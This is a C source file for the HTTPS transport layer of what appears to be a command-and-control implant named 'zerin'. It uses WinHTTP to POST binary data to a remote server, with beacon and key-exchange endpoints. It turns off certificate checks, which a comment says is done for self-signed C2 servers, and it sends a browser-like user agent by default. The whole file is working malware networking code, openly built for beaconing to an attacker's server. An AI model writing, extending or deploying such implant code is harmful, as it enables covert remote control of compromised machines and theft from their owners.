#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

typedef struct {
    HINTERNET   session;
    HINTERNET   connect;
    wchar_t     host[512];
    INTERNET_PORT port;
    BOOL        use_tls;
    char        user_agent[256];
} http_ctx_t;

// Convert narrow string to wide string
static int to_wide(const char *src, wchar_t *dst, size_t dst_chars) {
    return MultiByteToWideChar(CP_UTF8, 0, src, -1, dst, (int)dst_chars);
}

// Parse URL into host, port, and TLS flag
static int parse_url(const char *url, wchar_t *host, size_t host_chars,
                     INTERNET_PORT *port, BOOL *use_tls, wchar_t *path, size_t path_chars) {
    const char *p = url;
    *use_tls = FALSE;

    if (strncmp(p, "https://", 8) == 0) {
        *use_tls = TRUE;
        *port = 443;
        p += 8;
    } else if (strncmp(p, "http://", 7) == 0) {
        *port = 80;
        p += 7;
    } else {
        return -1;
    }

    // Extract host
    char host_narrow[512];

    if (*p == '[') {
        // IPv6: find closing bracket
        const char *bracket_end = strchr(p, ']');
        if (!bracket_end) return -1;
        size_t addr_len = (size_t)(bracket_end - p - 1);
        if (addr_len >= sizeof(host_narrow)) return -1;
        memcpy(host_narrow, p + 1, addr_len);
        host_narrow[addr_len] = '\0';
        p = bracket_end + 1;
        if (*p == ':') {
            long pval = strtol(p + 1, NULL, 10);
            if (pval > 0 && pval <= 65535)
                *port = (INTERNET_PORT)pval;
        }
        // find path start
        const char *slash = strchr(p, '/');
        to_wide(host_narrow, host, host_chars);
        if (slash) {
            to_wide(slash, path, path_chars);
        } else {
            path[0] = L'/'; path[1] = L'\0';
        }
    } else {
        // existing host parsing logic
        const char *host_end = strchr(p, '/');
        const char *port_sep = strchr(p, ':');

        if (port_sep && (!host_end || port_sep < host_end)) {
            size_t hlen = (size_t)(port_sep - p);
            if (hlen >= sizeof(host_narrow)) return -1;
            memcpy(host_narrow, p, hlen);
            host_narrow[hlen] = '\0';
            long pval = strtol(port_sep + 1, NULL, 10);
            if (pval > 0 && pval <= 65535)
                *port = (INTERNET_PORT)pval;
        } else {
            size_t hlen = host_end ? (size_t)(host_end - p) : strlen(p);
            if (hlen >= sizeof(host_narrow)) return -1;
            memcpy(host_narrow, p, hlen);
            host_narrow[hlen] = '\0';
        }

        to_wide(host_narrow, host, host_chars);

        // Path
        if (host_end) {
            to_wide(host_end, path, path_chars);
        } else {
            path[0] = L'/'; path[1] = L'\0';
        }
    }

    return 0;
}

int http_init(transport_t *t, const char *url, const char *user_agent) {
    http_ctx_t *ctx = (http_ctx_t *)calloc(1, sizeof(http_ctx_t));
    if (!ctx) return -1;

    strncpy(ctx->user_agent, user_agent ? user_agent : "Mozilla/5.0", 255);
    ctx->user_agent[255] = '\0';

    wchar_t ua_wide[256];
    to_wide(ctx->user_agent, ua_wide, 256);

    wchar_t path[512];
    if (parse_url(url, ctx->host, 512, &ctx->port, &ctx->use_tls, path, 512) != 0) {
        free(ctx);
        return -1;
    }

    ctx->session = WinHttpOpen(ua_wide,
                               WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                               WINHTTP_NO_PROXY_NAME,
                               WINHTTP_NO_PROXY_BYPASS, 0);
    if (!ctx->session) {
        free(ctx);
        return -1;
    }

    ctx->connect = WinHttpConnect(ctx->session, ctx->host, ctx->port, 0);
    if (!ctx->connect) {
        WinHttpCloseHandle(ctx->session);
        free(ctx);
        return -1;
    }

    t->ctx = ctx;
    return 0;
}

int http_send(transport_t *t, const char *endpoint,
              const uint8_t *data, size_t data_len,
              uint8_t **response, size_t *response_len) {
    http_ctx_t *ctx = (http_ctx_t *)t->ctx;
    if (!ctx) return -1;

    wchar_t ep_wide[512];
    to_wide(endpoint, ep_wide, 512);

    DWORD flags = ctx->use_tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(ctx->connect, L"POST", ep_wide,
                                           NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) return -1;

    // Self-signed cert handling: only ignore UNKNOWN_CA and CN_INVALID
    // which are necessary for self-signed C2 server certificates.
    // CERT_DATE_INVALID and CERT_WRONG_USAGE are NOT ignored to prevent
    // accepting expired or misused certificates in MITM scenarios.
    // TODO: implement certificate pinning to replace flag-based bypasses.
    if (ctx->use_tls) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
        if (!WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS,
                             &sec_flags, sizeof(sec_flags))) {
#ifdef _DEBUG
            printf("[DEBUG] WinHttpSetOption failed for security flags: %lu\n", GetLastError());
#endif
        }
    }

    // Set content type
    WinHttpAddRequestHeaders(request,
        L"Content-Type: application/octet-stream\r\n",
        (ULONG)-1L, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    // Send request
    BOOL ok = WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                  (LPVOID)data, (DWORD)data_len,
                                  (DWORD)data_len, 0);
    if (!ok) {
        WinHttpCloseHandle(request);
        return -1;
    }

    // Receive response
    ok = WinHttpReceiveResponse(request, NULL);
    if (!ok) {
        WinHttpCloseHandle(request);
        return -1;
    }

    // Check status code
    DWORD status_code = 0;
    DWORD status_size = sizeof(status_code);
    if (!WinHttpQueryHeaders(request,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &status_size,
        WINHTTP_NO_HEADER_INDEX)) {
        status_code = 0;  // Force failure path
    }

    if (status_code != 200) {
        WinHttpCloseHandle(request);
        return -1;
    }

    // Read response body (capped at 50 MiB to prevent OOM)
    #define HTTP_MAX_RESPONSE (50 * 1024 * 1024)
    size_t total_read = 0;
    size_t buf_cap = 4096;
    uint8_t *buf = (uint8_t *)malloc(buf_cap);
    if (!buf) { WinHttpCloseHandle(request); return -1; }

    DWORD bytes_available, bytes_read;
    while (WinHttpQueryDataAvailable(request, &bytes_available) && bytes_available > 0) {
        if (total_read + bytes_available > HTTP_MAX_RESPONSE) {
            free(buf); WinHttpCloseHandle(request); return -1;
        }
        if (total_read + bytes_available > buf_cap) {
            buf_cap = (total_read + bytes_available) * 2;
            if (buf_cap > HTTP_MAX_RESPONSE) buf_cap = HTTP_MAX_RESPONSE;
            uint8_t *new_buf = (uint8_t *)realloc(buf, buf_cap);
            if (!new_buf) { free(buf); WinHttpCloseHandle(request); return -1; }
            buf = new_buf;
        }
        if (!WinHttpReadData(request, buf + total_read, bytes_available, &bytes_read)) {
            free(buf);
            WinHttpCloseHandle(request);
            return -1;
        }
        total_read += bytes_read;
    }

    WinHttpCloseHandle(request);

    *response = buf;
    *response_len = total_read;
    return 0;
}

void http_cleanup(transport_t *t) {
    http_ctx_t *ctx = (http_ctx_t *)t->ctx;
    if (ctx) {
        if (ctx->connect) WinHttpCloseHandle(ctx->connect);
        if (ctx->session) WinHttpCloseHandle(ctx->session);
        free(ctx);
        t->ctx = NULL;
    }
}

// Transport vtable
transport_t transport_https = {
    .init = http_init,
    .send = http_send,
    .cleanup = http_cleanup,
    .ctx = NULL
};

int transport_do_key_exchange(transport_t *t, const char *base_url,
                              const uint8_t *kx_data, size_t kx_len,
                              uint8_t **response, size_t *response_len) {
    (void)base_url;
    return t->send(t, "/api/exchange", kx_data, kx_len, response, response_len);
}

int transport_do_beacon(transport_t *t, const char *base_url,
                        const uint8_t *beacon_data, size_t beacon_len,
                        uint8_t **response, size_t *response_len) {
    (void)base_url;
    return t->send(t, "/api/beacon", beacon_data, beacon_len, response, response_len);
}
